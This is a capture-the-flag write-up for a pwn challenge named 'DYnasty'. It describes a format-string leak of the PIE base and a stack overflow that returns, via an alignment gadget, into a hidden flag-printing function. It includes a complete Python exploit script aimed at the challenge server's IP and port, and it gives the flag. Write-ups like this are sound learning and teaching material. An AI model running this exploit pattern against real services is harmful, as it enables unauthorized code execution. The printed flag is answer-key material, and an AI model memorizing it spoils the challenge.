# DYnasty — pwn write-up

**Flag:** `Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}`

## Vulnerability

The binary is a 64-bit PIE executable. Its vulnerable function reads two strings into the same 64-byte stack buffer using unbounded `%s` conversions. After the first read, it passes the buffer to `printf` as the format string. That gives a format-string disclosure before the second read can overwrite the saved return address.

The hidden function `_Z2pfv` runs `cat D_A_flag.txt`. It is at ELF offset `0x1169`. The buffer starts at `rbp-0x40`, so the saved return address is 72 bytes from the buffer start: 64 bytes for the buffer and 8 for saved `rbp`.

## Leaking PIE and building the return chain

The format string `%26$p` prints a pointer at runtime that points to the `.fini_array` slot at PIE offset `0x3da8`. Subtracting that offset gives the randomized PIE base. The process then reads the second string, which can overwrite the return address.

A plain return to `_Z2pfv` can misalign the stack before its call to `system`. The `ret` instruction at offset `0x10d8` fixes the alignment. The chain is:

1. 72 bytes of padding.
2. `PIE base + 0x10d8` (alignment `ret`).
3. `PIE base + 0x1169` (flag routine).

## Exploit

```python
import re
import socket
import struct

HOST, PORT = "34.100.195.217", 5000
s = socket.create_connection((HOST, PORT))
s.recv(1024)  # Enter input:
s.sendall(b"%26$p\n")

response = b""
while b"Enter input again:" not in response:
    response += s.recv(4096)

leak = int(re.search(rb"0x[0-9a-fA-F]+", response).group(), 16)
pie_base = leak - 0x3da8
ret = pie_base + 0x10d8
win = pie_base + 0x1169

payload = b"A" * 72 + struct.pack("<QQ", ret, win) + b"\n"
s.sendall(payload)

while True:
    chunk = s.recv(4096)
    if not chunk:
        break
    print(chunk.decode(errors="replace"), end="")
```

## Result

The service executes the hidden routine and returns `Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}`.
